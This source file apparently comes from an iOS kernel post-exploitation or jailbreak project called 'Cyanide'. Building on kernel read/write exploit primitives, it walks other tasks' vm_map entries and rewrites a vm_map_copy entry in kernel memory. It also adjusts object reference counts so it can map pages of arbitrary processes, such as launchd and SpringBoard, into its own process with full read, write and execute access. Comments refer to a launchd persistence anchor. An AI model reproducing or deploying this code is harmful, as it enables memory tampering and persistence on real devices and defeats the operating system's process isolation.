//
//  vm.m
//  Cyanide
//
//  Created by seo on 3/29/26.
//

#import <Foundation/Foundation.h>
#import "RemoteCall.h"
#import "vm.h"
#import "../kexploit/krw.h"
#import "../kexploit/offsets.h"
#import "../kexploit/kutils.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/f2/f2_offsets_profile.h"

#define VM_PAGE_PACKED_PTR_BITS                         31
#define VM_PAGE_PACKED_PTR_SHIFT                        6
#define VM_KERNEL_POINTER_SIGNIFICANT_BITS              38
#define PAGE_MASK_K         (PAGE_SIZE - 1ULL)

// iOS 27 replaced the old 0x58-byte vm_map_entry (packed 31-bit page object
// at +0x3c, page-unit offset at +0x40) with a 0x40-byte entry holding a
// direct tagged 64-bit vm_object pointer at +0x28 and a byte-granular
// alias:12|offset:52 qword at +0x30.  The signed profile's
// off_vm_map_entry_vme_object_or_delta/vme_alias carry those exact offsets,
// so never index the entry through the legacy struct on this layout.
static inline bool vm_entry_is_tagged_layout(void)
{
    return off_vm_map_entry_vme_object_or_delta == 0x28 &&
           off_vm_map_entry_vme_alias == 0x30;
}

static inline bool vm_checked_kread64(uint64_t addr, uint64_t *out)
{
    uint64_t errorsBefore = krw_op_error_count();
    uint64_t v = kread64(addr);
    if (krw_op_error_count() != errorsBefore) return false;
    if (out) *out = v;
    return true;
}

extern kern_return_t mach_vm_allocate(task_t task, mach_vm_address_t *addr, mach_vm_size_t size, int flags);
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t addr, mach_vm_size_t size);
extern kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address, mach_vm_size_t size, mach_vm_offset_t mask, int flags, mem_entry_name_port_t object, memory_object_offset_t offset, boolean_t copy, vm_prot_t cur_protection, vm_prot_t max_protection, vm_inherit_t inheritance);

uint64_t vm_map_get_header(uint64_t vm_map_ptr)
{
    return vm_map_ptr + off_vm_map_hdr;
}

uint64_t vm_map_header_get_first_entry(uint64_t vm_header_ptr)
{
    return kread_ptr(vm_header_ptr + off_vm_map_header_links_next);
}

uint64_t vm_map_entry_get_next_entry(uint64_t vm_entry_ptr)
{
    return kread_ptr(vm_entry_ptr + off_vm_map_entry_links_next);
}

uint32_t vm_header_get_nentries(uint64_t vm_header_ptr)
{
    return kread32(vm_header_ptr + off_vm_map_header_nentries);
}

void vm_entry_get_range(uint64_t vm_entry_ptr, uint64_t *start_address_out, uint64_t *end_address_out)
{
    uint64_t range[2];
    kreadbuf(vm_entry_ptr + 0x10, &range[0], sizeof(range));
    if (start_address_out) *start_address_out = range[0];
    if (end_address_out) *end_address_out = range[1];
}

void vm_map_iterate_entries(uint64_t vm_map_ptr, void (^itBlock)(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop))
{
    uint64_t header = vm_map_get_header(vm_map_ptr);
    uint64_t entry = vm_map_header_get_first_entry(header);

    // The header links node is the circular-list sentinel on both layouts:
    // header==vm_map on iOS 27, vm_map+off_hdr on the legacy layout.
    for (int i = 0; i < 100000 && entry != 0; i++) {
        if (entry == vm_map_ptr || entry == header) break;
        uint64_t start = 0, end = 0;
        vm_entry_get_range(entry, &start, &end);

        BOOL stop = NO;
        itBlock(start, end, entry, &stop);
        if (stop) break;

        uint64_t next = vm_map_entry_get_next_entry(entry);
        if (!next || next == entry || next == vm_map_ptr || next == header) break;
        entry = next;
    }
}

uint64_t vm_map_find_entry(uint64_t vm_map_ptr, uint64_t address)
{
    __block uint64_t found_entry = 0;
    vm_map_iterate_entries(vm_map_ptr, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (address >= start && address < end) {
            found_entry = entry;
            *stop = YES;
        }
    });
    return found_entry;
}

bool VM_PACKING_IS_BASE_RELATIVE(struct VmPackingParams *p)
{
    return (p->vmpp_bits + p->vmpp_shift) <= VM_KERNEL_POINTER_SIGNIFICANT_BITS;
}

uint64_t vm_unpack_pointer(uint64_t packed, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        int64_t addr = (int64_t)packed;
        addr <<= (64 - params->vmpp_bits);
        addr >>= (64 - params->vmpp_bits - params->vmpp_shift);
        return (uint64_t)addr;
    }
    if (packed)
    {
        return (packed << params->vmpp_shift) + params->vmpp_base;
    }
    return 0;
}

uint64_t vm_pack_pointer(uint64_t ptr, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        return ptr >> params->vmpp_shift;
    }
    if (ptr)
    {
        return (ptr - params->vmpp_base) >> params->vmpp_shift;
    }
    return 0;
}

uint64_t VME_OFFSET(uint64_t vme_offset_raw)
{
    return vme_offset_raw << 12;
}

struct VMObject vm_get_object(uint64_t map, uint64_t address)
{
    struct VMObject result = {0};
 
    uint64_t entryAddr = vm_map_find_entry(map, address);
    if (!entryAddr) {
        printf("[%s:%d] vm_map_find_entry failed\n", __FUNCTION__, __LINE__);
        return result;
    }

    if (vm_entry_is_tagged_layout()) {
        uint64_t start = 0, end = 0, raw = 0, aliasRaw = 0;
        if (!vm_checked_kread64(entryAddr + 0x10, &start) ||
            !vm_checked_kread64(entryAddr + 0x18, &end) ||
            !vm_checked_kread64(entryAddr + off_vm_map_entry_vme_object_or_delta, &raw) ||
            !vm_checked_kread64(entryAddr + off_vm_map_entry_vme_alias, &aliasRaw)) {
            printf("[%s:%d] vm_map_entry read failed entry=0x%llx for user address 0x%llx\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)entryAddr,
                   (unsigned long long)address);
            return result;
        }
        if (raw == 0) {
            printf("[%s:%d] VM_OBJECT_NULL entry=0x%llx addr=0x%llx start=0x%llx end=0x%llx\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)entryAddr,
                   (unsigned long long)address,
                   (unsigned long long)start, (unsigned long long)end);
            return result;
        }
        uint64_t tag = raw & 3ULL;
        if (tag == 3) {
            printf("[%s:%d] submap entry raw=0x%llx submap=0x%llx addr=0x%llx\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)raw, (unsigned long long)(raw & ~3ULL),
                   (unsigned long long)address);
            return result;
        }
        if (tag == 1) {
            printf("[%s:%d] kernel_object entry raw=0x%llx addr=0x%llx (not mappable)\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)raw, (unsigned long long)address);
            return result;
        }
        if (tag != 0) {
            printf("[%s:%d] unsupported object tag=%llu raw=0x%llx entry=0x%llx\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)tag, (unsigned long long)raw,
                   (unsigned long long)entryAddr);
            return result;
        }
        uint64_t obj = f2_profile_preserve_ptr(raw & ~3ULL);
        if (!obj || !f2_profile_is_kptr(obj)) {
            printf("[%s:%d] invalid VM object 0x%llx raw=0x%llx entry=0x%llx addr=0x%llx start=0x%llx end=0x%llx alias=0x%llx\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)obj, (unsigned long long)raw,
                   (unsigned long long)entryAddr, (unsigned long long)address,
                   (unsigned long long)start, (unsigned long long)end,
                   (unsigned long long)aliasRaw);
            return result;
        }
        uint64_t objectOffs = aliasRaw & ~0xfffULL;
        result.vmAddress    = address;
        result.address      = obj;
        result.objectOffset = objectOffs;
        result.entryOffset  = address - start + objectOffs;
        return result;
    }
 
    struct vm_map_entry entry = {0};
    kreadbuf(entryAddr, &entry, sizeof(struct vm_map_entry));
 
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
 
    uint32_t vme_object = entry.vme_object_or_delta;
    uint64_t vmeObject = vm_unpack_pointer((uint64_t)vme_object, &params);
    if (!is_kaddr_valid(vmeObject)) {
        printf("[%s:%d] invalid VM object 0x%llx for user address 0x%llx\n",
               __FUNCTION__, __LINE__,
               (unsigned long long)vmeObject,
               (unsigned long long)address);
        return result;
    }
 
    uint64_t vme_offset_raw = entry.vme_offset;
    uint64_t objectOffs = VME_OFFSET(vme_offset_raw);
 
    uint64_t entryOffs = address - entry.links.start + objectOffs;
 
    result.vmAddress    = address;
    result.address      = vmeObject;
    result.objectOffset = objectOffs;
    result.entryOffset  = entryOffs;
 
    return result;
}
 

static struct VMShmem vm_create_shmem_with_object_len(struct VMObject *object, uint64_t len, bool capToObject);

struct VMShmem vm_create_shmem_with_object(struct VMObject *object)
{
    return vm_create_shmem_with_object_len(object, PAGE_SIZE, true);
}

// As above, for `len` bytes (a page multiple) instead of one page.
// capToObject: keep the mapping inside the size the object reports. Off only
// for a caller that knows the range is valid from elsewhere: a vnode object
// can report far less than its file (SFUI.ttf: 16 KB for 8.3 MB) while every
// page of it faults in fine through the file's own mapping.
static struct VMShmem vm_create_shmem_with_object_len(struct VMObject *object, uint64_t len, bool capToObject)
{
    struct VMShmem shmem = {0};
    if (!object || !is_kaddr_valid(object->address)) {
        printf("[%s:%d] invalid VM object 0x%llx\n",
               __FUNCTION__, __LINE__,
               object ? (unsigned long long)object->address : 0);
        return shmem;
    }
    
    uint64_t objectSize = mach_vm_round_page(
        kread64(object->address + off_vm_object_vo_un1_vou_size));

    // The local region is scaffolding, not a copy. All that is ever mapped is a
    // single page, at object->entryOffset (see the mach_vm_map below) -- the
    // allocation only has to be long enough for the named entry's range to
    // contain that page. Sizing it to the whole remote object made mapping a
    // page of the dyld shared cache ask for an 8 GB local allocation, which
    // cannot be satisfied; that is why the launchd persistence anchor failed
    // every time on iOS 17 while SpringBoard, whose objects are small, worked.
    uint64_t roundedSize = mach_vm_round_page(object->entryOffset + len);
    if (capToObject && objectSize && roundedSize > objectSize) roundedSize = objectSize;
 
    mach_vm_address_t localAddr = 0;
    kern_return_t ret = mach_vm_allocate(mach_task_self_, &localAddr, roundedSize, VM_FLAGS_ANYWHERE);
    if (ret != KERN_SUCCESS) {
        // Should now be rare: the allocation is sized to the mapped page, not
        // the whole object. Keep the detail in case it ever fails again.
        printf("[%s:%d] mach_vm_allocate failed: %s (vmAddr=%#llx object=%#llx "
               "alloc=%#llx (object=%#llx) objectOffset=%#llx entryOffset=%#llx)\n",
               __FUNCTION__, __LINE__, mach_error_string(ret),
               (unsigned long long)object->vmAddress,
               (unsigned long long)object->address,
               (unsigned long long)roundedSize,
               (unsigned long long)objectSize,
               (unsigned long long)object->objectOffset,
               (unsigned long long)object->entryOffset);
        return shmem;
    }
 
    mach_port_t memoryObject = MACH_PORT_NULL;
    memory_object_size_t entrySize = roundedSize;
    ret = mach_make_memory_entry_64(mach_task_self_, &entrySize, (memory_object_offset_t)localAddr, VM_PROT_READ | VM_PROT_WRITE, &memoryObject, MACH_PORT_NULL);
    if (ret != KERN_SUCCESS) {
        printf("[%s:%d] mach_make_memory_entry_64 failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    // Each hop below feeds the next read and, ultimately, the ref_count bump
    // and the zone-element write at nextAddr. A failed read zero-fills, so an
    // unchecked chain would end in a write through a garbage pointer. Validate
    // every hop and back out (releasing the entry and the scaffolding) instead.
    uint64_t shmemNamedEntry = task_get_ipc_port_kobject(task_self(), memoryObject);
    if (!is_kaddr_valid(shmemNamedEntry)) {
        printf("[%s:%d] invalid named entry %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)shmemNamedEntry);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    uint64_t shmemVMCopyAddr = kread64(shmemNamedEntry + off_vm_named_entry_backing_copy);
    if (!is_kaddr_valid(shmemVMCopyAddr)) {
        printf("[%s:%d] invalid backing copy %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)shmemVMCopyAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    // Locate the first vm_map_entry of the vm_map_copy backing the named
    // entry. The copy header position moved across XNU revisions (the v28
    // iOS 27 build has the list head at +0; older headers expose
    // c_u.hdr.links.next at +off_vm_named_entry_size, 0x20). Probe the known
    // offsets and accept a candidate only after reading a plausible entry
    // range and, on the tagged layout, a valid direct vm_object pointer.
    bool taggedLayout = vm_entry_is_tagged_layout();
    uint64_t copyEntrySize = taggedLayout ? 0x40 : sizeof(struct vm_map_entry);
    uint64_t nextAddr = 0;
    uint64_t copyOffsets[16];
    int copyOffsetCount = 0;
    if (taggedLayout) {
        copyOffsets[copyOffsetCount++] = 0x00;
        copyOffsets[copyOffsetCount++] = off_vm_named_entry_size;
        for (uint64_t off = 0x08; off <= 0x40; off += 8) {
            bool seen = false;
            for (int j = 0; j < copyOffsetCount; j++)
                if (copyOffsets[j] == off) seen = true;
            if (!seen) copyOffsets[copyOffsetCount++] = off;
        }
    } else {
        copyOffsets[copyOffsetCount++] = off_vm_named_entry_size;
        copyOffsets[copyOffsetCount++] = 0x00;
    }
    for (int ci = 0; ci < copyOffsetCount; ci++) {
        uint64_t cand = kread64(shmemVMCopyAddr + copyOffsets[ci]);
        if (!f2_profile_is_kptr(cand) || (cand & 7ULL)) continue;
        uint64_t s = 0, e = 0;
        if (!vm_checked_kread64(cand + 0x10, &s) ||
            !vm_checked_kread64(cand + 0x18, &e)) continue;
        if (!(s < e) || (s & 0xfffULL) || (e & 0xfffULL) || (e - s) > (1ULL << 40)) continue;
        if (taggedLayout) {
            uint64_t raw = 0;
            if (!vm_checked_kread64(cand + off_vm_map_entry_vme_object_or_delta, &raw)) continue;
            if (raw == 0 || (raw & 3ULL) != 0) continue;
            uint64_t obj = f2_profile_preserve_ptr(raw & ~3ULL);
            if (!obj || !f2_profile_is_kptr(obj)) continue;
        }
        nextAddr = cand;
        if (copyOffsets[ci] != (taggedLayout ? 0x00 : off_vm_named_entry_size)) {
            printf("[%s:%d] vm_map_copy entry list at +0x%llx; entry=%#llx\n",
                   __FUNCTION__, __LINE__, (unsigned long long)copyOffsets[ci],
                   (unsigned long long)nextAddr);
        }
        break;
    }
    if (!is_kaddr_valid(nextAddr)) {
        printf("[%s:%d] invalid copy entry (copy=%#llx +0=%#llx +0x%x=%#llx)\n",
               __FUNCTION__, __LINE__, (unsigned long long)shmemVMCopyAddr,
               (unsigned long long)kread64(shmemVMCopyAddr),
               off_vm_named_entry_size,
               (unsigned long long)kread64(shmemVMCopyAddr + off_vm_named_entry_size));
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    // Storage for both layouts: the legacy struct (up to 0x58 bytes) is used
    // only when vm_entry_is_tagged_layout() is false; the iOS 27 layout is
    // exactly 0x40 bytes and is edited strictly at the profile offsets.
    struct vm_map_entry entry = {0};
    uint8_t *entryBytes = (uint8_t *)&entry;
    // A failed read zero-fills, and zeros pass the object checks below --
    // then the patched copy would be written back over the real entry. Bail
    // out unless every read of the entry succeeded.
    uint64_t errorsBefore = krw_op_error_count();
    kreadbuf(nextAddr, entryBytes, copyEntrySize);
    if (krw_op_error_count() != errorsBefore) {
        printf("[%s:%d] copy entry read failed at %#llx — not mapping\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }

    if (taggedLayout) {
        uint64_t copyRaw = 0, aliasRaw = 0;
        memcpy(&copyRaw, entryBytes + off_vm_map_entry_vme_object_or_delta, sizeof(copyRaw));
        memcpy(&aliasRaw, entryBytes + off_vm_map_entry_vme_alias, sizeof(aliasRaw));
        uint64_t copyObj = (copyRaw & 3ULL) == 0
            ? f2_profile_preserve_ptr(copyRaw & ~3ULL) : 0;
        if (copyRaw == 0 || (copyRaw & 3ULL) != 0 || !copyObj ||
            !f2_profile_is_kptr(copyObj)) {
            printf("[%s:%d] copy entry is not a normal vm_object raw=0x%llx at %#llx — not mapping\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)copyRaw, (unsigned long long)nextAddr);
            mach_port_deallocate(mach_task_self_, memoryObject);
            mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
            return shmem;
        }
        if (!kadjust32_stable(object->address + off_vm_object_ref_count,
                              +1, NULL, NULL)) {
            printf("[%s:%d] refusing to map: ref_count at %#llx would not settle\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)(object->address + off_vm_object_ref_count));
            mach_port_deallocate(mach_task_self_, memoryObject);
            mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
            return shmem;
        }
        uint64_t newRaw = f2_profile_preserve_ptr(object->address) & ~3ULL;
        uint64_t newAlias = (object->objectOffset & ~0xfffULL) |
                            (aliasRaw & 0xfffULL);
        memcpy(entryBytes + off_vm_map_entry_vme_object_or_delta, &newRaw, sizeof(newRaw));
        memcpy(entryBytes + off_vm_map_entry_vme_alias, &newAlias, sizeof(newAlias));
    } else {
        if (entry.vme_kernel_object || entry.is_sub_map) {
            printf("[%s:%d] Entry cannot be a submap or kernel object\n", __FUNCTION__, __LINE__);
            mach_port_deallocate(mach_task_self_, memoryObject);
            mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
            return shmem;
        }

        struct VmPackingParams params = {0};
        params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
        params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
        params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
        params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
        uint64_t packedPointer = vm_pack_pointer(object->address, &params);

        // Account for the extra reference the patched copy entry below is about to
        // hold on this object. The kernel keeps its page accounting in the same
        // 32-byte write window, so bump the count only while it is holding still --
        // see kadjust32_stable(). If it will not settle, back out instead of
        // guessing: a ref_count left too low frees the object out from under
        // whoever else has it mapped.
        if (!kadjust32_stable(object->address + off_vm_object_ref_count,
                              +1, NULL, NULL)) {
            printf("[%s:%d] refusing to map: ref_count at %#llx would not settle\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)(object->address + off_vm_object_ref_count));
            mach_port_deallocate(mach_task_self_, memoryObject);
            mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
            return shmem;
        }

        entry.vme_object_or_delta = (uint32_t)packedPointer;
        entry.vme_offset = object->objectOffset;
    }

    if (!kwrite_zone_element(nextAddr, entryBytes, copyEntrySize)) {
        // Don't map it. The reference taken above is deliberately KEPT: the
        // entry may already point at the object (partial write), and dropping
        // the reference could free the object under it. A leaked reference
        // is harmless; a missing one is a use-after-free.
        printf("[%s:%d] copy entry write failed at %#llx — not mapping\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    mach_vm_address_t mappedAddr = 0;
    vm_prot_t curProt = VM_PROT_ALL | VM_PROT_IS_MASK;
    vm_prot_t maxProt = VM_PROT_ALL | VM_PROT_IS_MASK;
 
    ret = mach_vm_map(mach_task_self_, &mappedAddr, len, 0,
                       VM_FLAGS_ANYWHERE, memoryObject,
                       (memory_object_offset_t)object->entryOffset,
                       FALSE, curProt, maxProt, VM_INHERIT_NONE);
    if (ret != KERN_SUCCESS) {
        printf("[%s:%d] mach_vm_map failed: %s (len=%#llx entryOffset=%#llx entry=%#llx object size=%#llx)\n",
               __FUNCTION__, __LINE__, mach_error_string(ret), (unsigned long long)len,
               (unsigned long long)object->entryOffset, (unsigned long long)roundedSize, (unsigned long long)objectSize);
        mappedAddr = 0;
    }
 
    ret = mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
    if (ret != KERN_SUCCESS)
        printf("[%s:%d] mach_vm_deallocate failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
 
    shmem.port          = (uint64_t)memoryObject;
    shmem.remoteAddress = object->vmAddress;
    shmem.localAddress  = (uint64_t)mappedAddr;
    shmem.used          = (mappedAddr != 0);
 
    return shmem;
}

struct VMShmem vm_map_remote_page(uint64_t vmMap, uint64_t address)
{
    struct VMShmem shmem = {0};
    struct VMObject vmObject = vm_get_object(vmMap, address);
    if (!vmObject.address)
    {
        printf("[%s:%d] Failed to get VM object for 0x%llx\n", __FUNCTION__, __LINE__, (unsigned long long)address);
        return shmem;
    }
 
    return vm_create_shmem_with_object(&vmObject);
}

bool vmmapentryneedsfault(uint64_t vmMap, uint64_t address, uint32_t *out_prot)
{
    if (!vm_entry_is_tagged_layout()) return false;
    uint64_t entryAddr = vm_map_find_entry(vmMap, address);
    if (!entryAddr) return false;
    uint64_t raw = 0;
    if (!vm_checked_kread64(entryAddr + off_vm_map_entry_vme_object_or_delta, &raw))
        return false;
    if (raw != 0) return false;
    if (out_prot) {
        uint64_t flags = 0;
        *out_prot = 0;
        if (vm_checked_kread64(entryAddr + 0x38, &flags))
            *out_prot = (uint32_t)((flags >> 4) & 7ULL);
    }
    return true;
}

// Entry facts for walking another task's map without re-searching it per
// page (vm_map_remote_page looks the address up from the first entry every
// time). NO when the entry can't be read.
bool vm_map_entry_info(uint64_t entryAddr, struct VMEntryInfo *out)
{
    if (!out || !is_kaddr_valid(entryAddr)) return false;
    if (vm_entry_is_tagged_layout()) {
        uint8_t raw[0x40];
        uint64_t errorsBefore = krw_op_error_count();
        kreadbuf(entryAddr, raw, sizeof(raw));
        if (krw_op_error_count() != errorsBefore) return false;
        uint64_t start = 0, end = 0, objRaw = 0, alias = 0, flags = 0;
        memcpy(&start, raw + 0x10, 8);
        memcpy(&end, raw + 0x18, 8);
        memcpy(&objRaw, raw + off_vm_map_entry_vme_object_or_delta, 8);
        memcpy(&alias, raw + off_vm_map_entry_vme_alias, 8);
        memcpy(&flags, raw + 0x38, 8);
        out->start = start;
        out->end = end;
        out->isSubmap = ((objRaw & 3ULL) == 3ULL);
        out->protection = (uint32_t)((flags >> 4) & 7ULL);
        out->offset = alias & ~0xfffULL;
        out->object = 0;
        if (!out->isSubmap && objRaw != 0 && (objRaw & 3ULL) == 0) {
            uint64_t obj = f2_profile_preserve_ptr(objRaw & ~3ULL);
            if (obj && f2_profile_is_kptr(obj)) out->object = obj;
        }
        return true;
    }
    struct vm_map_entry entry = {0};
    uint64_t errorsBefore = krw_op_error_count();
    kreadbuf(entryAddr, &entry, sizeof(entry));
    if (krw_op_error_count() != errorsBefore) return false;
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
    out->start = entry.links.start;
    out->end = entry.links.end;
    out->isSubmap = entry.is_sub_map;
    out->protection = (uint32_t)entry.protection;
    out->offset = VME_OFFSET(entry.vme_offset);
    out->object = entry.is_sub_map ? 0 : vm_unpack_pointer((uint64_t)entry.vme_object_or_delta, &params);
    if (out->object && !is_kaddr_valid(out->object)) out->object = 0;
    return true;
}

struct VMShmem vm_map_object_range(uint64_t object, uint64_t objectOffset, uint64_t len)
{
    // Absolute object offset with a zero entry offset: the copy entry is
    // patched with vme_offset = objectOffset (0 here), so the mapping offset
    // alone selects the bytes.
    struct VMObject o = { .vmAddress = 0, .address = object, .objectOffset = 0, .entryOffset = objectOffset };
    return vm_create_shmem_with_object_len(&o, len, true);
}

struct VMShmem vm_map_file_object_range(uint64_t object, uint64_t objectOffset, uint64_t len)
{
    struct VMObject o = { .vmAddress = 0, .address = object, .objectOffset = 0, .entryOffset = objectOffset };
    return vm_create_shmem_with_object_len(&o, len, false);
}

void vm_shmem_release(struct VMShmem *shmem, uint64_t len)
{
    if (!shmem) return;
    if (shmem->localAddress) mach_vm_deallocate(mach_task_self_, (mach_vm_address_t)shmem->localAddress, len);
    if (shmem->port) mach_port_deallocate(mach_task_self_, (mach_port_name_t)shmem->port);
    memset(shmem, 0, sizeof(*shmem));
}

